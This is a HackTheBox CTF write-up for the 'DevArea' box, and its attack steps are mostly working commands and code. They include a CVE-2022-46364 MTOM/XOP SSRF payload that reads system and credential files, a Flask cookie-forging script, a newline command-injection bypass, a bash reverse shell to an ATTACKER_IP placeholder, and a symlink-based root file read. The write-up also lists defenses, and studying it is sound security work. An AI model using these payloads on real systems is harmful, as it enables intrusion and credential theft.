---
tags:
  - CTF
  - HackTheBox
  - writeup
  - cxf-ssrf
  - xxe
  - mtom-xop
  - java-deserialization
  - soap
  - hoverfly
  - flask
  - cookie-forge
  - symlink
  - command-injection
  - linux-privesc
difficulty: Medium
platform: HackTheBox
date: 2026-04-01
status: Pwned ✅
flags:
  user: 6ce4ff74cfabec96315dc1a2a3659f8a
  root: aa9eea42d06fbaf4ef32d6a42161b35c
---

# DevArea — HackTheBox

## Summary

DevArea is a medium Linux box centered on a Java-based SOAP service built with Apache CXF 3.2.14, vulnerable to CVE-2022-46364 (MTOM/XOP SSRF with arbitrary file read). Initial access required chaining the SSRF to exfiltrate credentials from a Hoverfly proxy service, then forging a Flask session cookie to exploit a command injection in a monitoring web app running as the `syswatch` user. Privilege escalation to root abused a sudo rule on `syswatch.sh` combined with a two-hop relative symlink planted in the logs directory to read `/root/root.txt`.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `6ce4ff74cfabec96315dc1a2a3659f8a` |
| Root flag | `aa9eea42d06fbaf4ef32d6a42161b35c` |

---

## Enumeration

```bash
echo "10.129.15.164 devarea.htb" | sudo tee -a /etc/hosts
nmap -sC -sV -T4 -oA devarea_init 10.129.15.164
```

```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5 (anonymous login allowed)
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp   open  http    Apache httpd 2.4.58 -> devarea.htb
8080/tcp open  http    Jetty 9.4.27.v20200227
8500/tcp open  http    Golang net/http (proxy, requires auth)
8888/tcp open  http    Hoverfly Dashboard (Angular)
```

Anonymous FTP exposed `employee-service.jar` in `/pub`.

---

## Step 1 — JAR Analysis: Apache CXF SOAP Service

```bash
jar xf employee-service.jar htb/devarea/ServerStarter.class htb/devarea/EmployeeServiceImpl.class
java -jar cfr-0.152.jar ServerStarter.class
java -jar cfr-0.152.jar EmployeeServiceImpl.class
```

Key findings from decompiled source:
- Service binds to `http://0.0.0.0:8080/employeeservice`
- Exposes single operation: `submitReport(Report)` — reflects all fields in response
- pom.xml confirms **Apache CXF 3.2.14**

```bash
curl -s http://devarea.htb:8080/employeeservice?wsdl
```

> [!important] **CXF Version Is the Key**
> CXF 3.2.14 is vulnerable to CVE-2022-46364 — SSRF via MTOM/XOP Include elements. The server fetches any URL or `file://` URI embedded in an `xop:Include` href and returns content base64-encoded in the SOAP response.

---

## Step 2 — CVE-2022-46364: MTOM/XOP SSRF + File Read

```bash
cat > /tmp/mtom_read.txt << PAYLOAD
--MIMEBoundary
Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
Content-Transfer-Encoding: 8bit
Content-ID: <rootpart@example.com>

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
  xmlns:dev="http://devarea.htb/"
  xmlns:xop="http://www.w3.org/2004/08/xop/include">
  <soapenv:Header/>
  <soapenv:Body><dev:submitReport><arg0>
    <employeeName>test</employeeName>
    <department>IT</department>
    <content><xop:Include href="file:///etc/passwd"/></content>
    <confidential>false</confidential>
  </arg0></dev:submitReport></soapenv:Body>
</soapenv:Envelope>
--MIMEBoundary--
PAYLOAD

sed -i 's/$/\r/' /tmp/mtom_read.txt
curl -s -X POST http://devarea.htb:8080/employeeservice \
  -H 'Content-Type: multipart/related; type="application/xop+xml"; boundary="MIMEBoundary"; start="<rootpart@example.com>"; start-info="text/xml"' \
  --data-binary @/tmp/mtom_read.txt \
  | grep -oP '(?<=Content: )[^<]+' | base64 -d
```

Content is returned base64-encoded. Useful files read:
- `/etc/passwd` — identified users `dev_ryan` and `syswatch`
- `/etc/systemd/system/hoverfly.service` — leaked Hoverfly credentials: `admin:O7IJ27MyyXiU`
- `/etc/syswatch.env` — leaked Flask secret key and admin password
- `/home/dev_ryan/syswatch-v1.zip` — syswatch source code

> [!note] **MTOM/XOP Reflection Pattern**
> CXF processes MTOM multipart messages and replaces `xop:Include` elements with the fetched content before passing to the service implementation. The `content` field (a string) gets base64-encoded binary content embedded inline in the SOAP response. DTD-based XXE is blocked but XOP is not.

---

## Step 3 — Hoverfly JWT + Proxy Mode Switch

```bash
# Get JWT token
curl -s -X POST http://devarea.htb:8888/api/token-auth \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"O7IJ27MyyXiU"}'

# Switch to spy mode (forwards unmatched requests)
TOKEN="<jwt>"
curl -s -X PUT http://devarea.htb:8888/api/v2/hoverfly/mode \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"mode":"spy"}'
```

Flask syswatch GUI confirmed running on `127.0.0.1:7777` via MTOM SSRF:
```bash
# XOP fetches http://127.0.0.1:7777/login and returns HTML
<xop:Include href="http://127.0.0.1:7777/login"/>
```

> [!tip] **Enumerating Hoverfly API Endpoints**
> The Angular dashboard JS bundle contains hardcoded API paths. `curl -s http://target:8888/main.*.js | grep -oE '"(/api[^"]{0,60})"'` reveals undocumented endpoints including `/api/token-auth` which differs from the documented `/api/v2/token-generation`.

---

## Step 4 — Flask Cookie Forge + Command Injection (shell as dev_ryan)

From `/etc/syswatch.env`:
```
SYSWATCH_SECRET_KEY=f3ac48a6006a13a37ab8da0ab0f2a3200d8b3640431efe440788beaefa236725
```

Forge session cookie using Flask's internal signing algorithm:

```python
import hmac, hashlib, base64, json, time, zlib, struct, re

key = re.search(r'SYSWATCH_SECRET_KEY=(\S+)', open('/etc/syswatch.env').read()).group(1).encode()
derived = hmac.new(key, b'cookie-session', hashlib.sha1).digest()
payload = json.dumps({"user_id": 1, "username": "admin"}, separators=(',', ':')).encode()
compressed = zlib.compress(payload)
if len(compressed) + 1 < len(payload):
    payload = b'.' + compressed
def b64e(s): return base64.urlsafe_b64encode(s).rstrip(b'=')
payload_b64 = b64e(payload)
ts_bytes = struct.pack('>I', int(time.time())).lstrip(b'\x00') or b'\x00'
value = payload_b64 + b'.' + b64e(ts_bytes)
print((value + b'.' + b64e(hmac.new(derived, value, hashlib.sha1).digest())).decode())
```

The `/service-status` route uses `subprocess.run(..., shell=True)` with an incomplete server-side regex `^[^;/\&.<>\rA-Z]*$`. Newlines are not blocked, enabling command injection.

Set up Hoverfly middleware reverse shell to get initial shell as dev_ryan:

```bash
TOKEN=$(curl -s -X POST http://devarea.htb:8888/api/token-auth \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"O7IJ27MyyXiU"}' | grep -o '"token":"[^"]*"' | cut -d'"' -f4)

curl -s -X PUT http://devarea.htb:8888/api/v2/hoverfly/middleware \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"binary":"/bin/bash","script":"bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1"}'

curl -s --proxy http://devarea.htb:8500 \
  --proxy-user admin:O7IJ27MyyXiU \
  http://www.test.com/ &
```

```
dev_ryan@devarea:/opt/HoverFly$ cat ~/user.txt
6ce4ff74cfabec96315dc1a2a3659f8a
```

---

## Step 5 — Privesc: Symlink Chain via syswatch Injection

Sudo rule:
```
dev_ryan ALL=(root) NOPASSWD: /opt/syswatch/syswatch.sh
```

The `logs` subcommand runs as root and reads files from `/opt/syswatch/logs/`. It allows symlinks pointing to `/var/log/*` or relative targets matching `^[A-Za-z0-9_.-]+$`.

Flask `/service-status` runs as `syswatch` (uid=984) which owns `/opt/syswatch/logs/`. Inject Python via the command injection to create a two-hop symlink chain:

```python
# Step 1: absolute symlink (blocked if target doesn't start with /var/log/)
# Step 2: relative symlink -> passes the regex check, resolves within LOG_DIR
import os
os.symlink('/root/root.txt', '/opt/syswatch/logs/pivot')   # blocked by view_logs
os.symlink('pivot', '/opt/syswatch/logs/rootread')          # relative - passes check
```

The `view_logs` relative symlink check resolves `pivot` to `LOG_DIR/pivot` = `/opt/syswatch/logs/pivot` which points to `/root/root.txt`. When `sudo syswatch.sh logs rootread` runs as root, it follows the chain and cats the file.

```bash
sudo /opt/syswatch/syswatch.sh logs rootread
# aa9eea42d06fbaf4ef32d6a42161b35c
```

---

## Attack Chain Summary

```
FTP anonymous -> employee-service.jar
-> JAR decompile: Apache CXF 3.2.14 on port 8080
-> CVE-2022-46364: MTOM/XOP SSRF file read
-> /etc/systemd/system/hoverfly.service -> Hoverfly creds admin:O7IJ27MyyXiU
-> /etc/syswatch.env -> Flask secret key + admin password
-> /home/dev_ryan/syswatch-v1.zip -> syswatch source (Flask app port 7777)
-> Hoverfly JWT token via /api/token-auth
-> Hoverfly spy mode -> proxy to 127.0.0.1:7777
-> Flask cookie forge using real secret key
-> /service-status command injection (shell=True, newline bypass)
-> Hoverfly middleware -> reverse shell as dev_ryan -> user flag
-> service-status injection runs as syswatch (owns /opt/syswatch/logs/)
-> Python injection creates two-hop relative symlink in logs dir
-> sudo syswatch.sh logs rootread (runs as root) -> follows chain -> root flag
```

---

## Key Concepts

**CVE-2022-46364: CXF MTOM/XOP SSRF**
Apache CXF processes MTOM multipart SOAP messages and replaces `xop:Include` elements by fetching the referenced URI server-side. When `href="file:///etc/passwd"` or `href="http://internal-service/"` is used, CXF fetches the content and embeds it base64-encoded in the response. DTD-based XXE is blocked in modern CXF but XOP processing was not disabled until 3.3.11/3.4.4. The content field of a string-typed SOAP parameter is the ideal injection point since binary content gets transparently base64-encoded.

**Forging Flask Session Cookies**
Flask uses `itsdangerous.URLSafeTimedSerializer` with salt `cookie-session` and HMAC-SHA1 for session cookies. When the secret key is known (leaked via file read), cookies can be forged without the `itsdangerous` or `flask` libraries by reimplementing the signing algorithm: derive a key via HMAC-SHA1(secret, salt), compress and base64url-encode the JSON payload, add a timestamp, then sign with HMAC-SHA1.

**Regex Bypass via Newline Injection**
The server-side regex `^[^;/\&.<>\rA-Z]*$` blocks most injection characters but permits newlines (`\n`). Since `subprocess.run([cmd], shell=True)` passes the entire string to bash, a newline acts as a command separator equivalent to `;`. Combined with `$(pwd|head -c1)` for `/` and `tee` instead of `>`, arbitrary commands can be executed despite the filtering.

**Two-Hop Relative Symlink for Privileged File Read**
The `view_logs` function in syswatch blocks absolute symlinks unless they point to `/var/log/*`, but allows relative symlinks matching `^[A-Za-z0-9_.-]+$` and resolves them within `LOG_DIR`. By creating `logs/rootread -> pivot` (relative) and `logs/pivot -> /root/root.txt` (absolute, blocked directly), the sudo-elevated `logs` command follows the relative link to the absolute one and reads the target as root.

**Hoverfly Proxy Mode**
Hoverfly is a service virtualization tool that can run in multiple modes. In `simulate` mode it only serves recorded responses. In `spy` mode it forwards unmatched requests to real destinations. The mode can be switched via the REST API using a JWT token obtained from `/api/token-auth`. This enabled using the proxy on port 8500 to reach Flask on `127.0.0.1:7777`.

---

## Detection / Defense

| Control | What it Prevents |
|---------|-----------------|
| Disable XOP processing in CXF (`allowExternalReference=false`) | CVE-2022-46364 SSRF/file read |
| Use subprocess with `shell=False` and arg list | Command injection via newline/shell metacharacters |
| Generate Flask secret key from secure random source, never store in world-readable files | Session cookie forgery |
| Restrict symlink following in privileged scripts (`-L` checks on all paths) | Symlink-based file read escalation |
| Apply file ACLs to prevent service accounts writing to monitored directories | Symlink planting by lower-privilege services |
| Hoverfly: enable auth on admin API, disable proxy mode by default | Unauthorized proxy access to internal services |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `cfr-0.152.jar` | Java class decompiler |
| `curl` | SOAP/HTTP interaction, MTOM payloads |
| `ffuf` | Web directory and vhost enumeration |
| Python3 (stdlib) | Cookie forging, injection delivery |
| `sqlite3` | DB inspection |
| `getfacl` | ACL enumeration |

---

## Lessons Learned

1. **Decompile all JARs found on FTP.** The `employee-service.jar` contained the exact CXF version in `pom.xml` and the service endpoint path, both of which were essential for exploitation. Always enumerate FTP completely before moving on.

2. **Check JS bundles for API paths.** The Hoverfly Angular dashboard embedded `/api/token-auth` in the minified JS. When an API requires auth and the obvious token endpoints 404, grep the frontend bundle — developers often hardcode internal API paths.

3. **Regex character class negation can be bypassed by omission.** The filter `[^;/\&.<>\rA-Z]` looks comprehensive but misses `\n`, `$`, `(`, `)`, and backticks. When reviewing injection filters, enumerate what IS allowed rather than what is blocked.

4. **File read primitives unlock the full attack surface.** Reading `/etc/systemd/system/*.service` files revealed credentials. Reading `/etc/syswatch.env` gave the Flask secret key. Reading source from FTP gave the app architecture. Treat arbitrary file read as a high-severity finding even without direct code execution.

5. **Two-hop symlinks bypass single-level path checks.** When a privileged operation validates a symlink target but doesn't recursively validate the chain, plant an intermediate symlink at the first hop with an allowed path, and an absolute target at the second hop. This pattern applies wherever symlinks are followed by elevated processes with incomplete validation.

---

*HackTheBox — DevArea | Pwned*
